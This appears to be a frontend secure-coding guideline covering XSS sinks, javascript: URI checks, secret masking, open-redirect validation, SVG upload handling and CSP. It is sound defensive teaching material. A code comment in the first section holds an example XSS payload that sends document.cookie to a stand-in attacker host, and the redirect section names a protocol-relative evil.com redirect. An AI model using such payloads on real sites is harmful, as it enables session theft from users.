# Frontend Security, Sanitization & Privacy-by-Design Engineering

**Domain:** `frontend` · **Difficulty:** `Fundamental -> Expert` · **Modality:** `[MUST]` for every untrusted string, link, upload, and auth flow

---

## 1. Fundamental: Untrusted HTML, Markdown & URL Sinks

- **`[MUST]`** Treat **every** string from URL query params, API responses, LLM tool outputs, webhooks, Markdown files, and CSV imports as untrusted attacker-controlled input.
- **`[MUST]`** Never pass unsanitized strings into `dangerouslySetInnerHTML`, `v-html`, `{@html ...}`, or `element.innerHTML`. When rich HTML rendering is genuinely required, sanitize through `DOMPurify.sanitize(dirty, { USE_PROFILES: { html: true } })`.
- **`[MUST]`** Validate dynamic `<a href={url}>` and `<img src={url}>` protocols before rendering! React escapes HTML entities inside JSX children, **but React does NOT block `javascript:` URIs in `href` attributes** prior to explicit protocol checks:

```tsx
// WRONG — XSS vector if `userProfile.website` is "javascript:fetch('https://evil.example/...' + document.cookie)"
<a href={userProfile.website}>Visit website</a>

// RIGHT — Explicit allowlist protocol parser (`http:` / `https:` / `mailto:`)
function safeExternalHref(raw: string): string | undefined {
  try {
    const parsed = new URL(raw);
    return ['https:', 'http:', 'mailto:'].includes(parsed.protocol) ? parsed.toString() : undefined;
  } catch {
    return undefined;
  }
}

const href = safeExternalHref(userProfile.website);
{href ? (
  <a href={href} target="_blank" rel="noopener noreferrer">
    {userProfile.website}
  </a>
) : (
  <span className="text-muted">Unverified URL</span>
)}
```

---

## 2. Intermediate: Secret Masking, Clipboard Hygiene & Autofill Safety

- **`[MUST]`** Render API keys, webhook secrets, PATs, and recovery codes **masked by default** (`sk_live_••••••••49f2`) with an explicit `Reveal secret` `<button type="button" aria-pressed={revealed}>` and `Copy secret` button.
- **`[MUST]`** Disable spellcheck, autocapitalize, and browser telemetry caching on sensitive secret/token inputs:
  ```html
  <input
    id="api-secret"
    type="password"
    autocomplete="off"
    autocorrect="off"
    autocapitalize="off"
    spellcheck="false"
    data-1p-ignore="false"
  />
  ```
- **`[MUST]`** Never block `paste` (`onPaste={e => e.preventDefault()}`) on password or 2FA inputs—blocking paste violates **WCAG 2.2 SC 3.3.8 (Accessible Authentication)** and forces users away from password managers.
- **`[SHOULD]`** Redact PII (emails, card PANs, bearer tokens, session IDs) from client-side error breadcrumbs (`Sentry`/`Datadog`) and add `data-privacy="mask"` on sensitive DOM containers when session replay exists.

---

## 3. Advanced: Open-Redirect Defense, Tabnabbing & File Upload Hardening

- **`[MUST]`** Validate post-login `?next=` / `?returnTo=` parameters so they resolve strictly to **same-origin relative paths** (`next.startsWith('/') && !next.startsWith('//') && !next.startsWith('/\')`). Reject protocol-relative `//evil.com` redirects!
- **`[MUST]`** Validate file uploads on **both** MIME/magic-byte signature and size ceiling before previewing; never render user-uploaded `.svg` files inline or via direct same-origin `<object>`/`<iframe>` (`<svg>` can execute inline `<script>`!). Serve user avatars via `<img>` from a sandboxed CDN origin (`Content-Security-Policy: sandbox`).

---

## 4. Expert: Strict Content-Security-Policy (CSP) & Trusted Types Compatibility

- **`[SHOULD]`** Design styles and animations to work cleanly under nonce-based CSP (`script-src 'nonce-...' 'strict-dynamic'`):
  - Avoid runtime CSS-in-JS libraries that inject un-nonced `<style>` tags on every render; prefer static build-time CSS (`Tailwind`, `CSS Modules`, `pristine-tokens.css`) + CSS Custom Properties (`style={{ '--progress': pct }}`).
  - Never use `new Function(...)` or `eval(...)` for client-side filter expressions or formula evaluators; write a small deterministic recursive-descent parser instead.
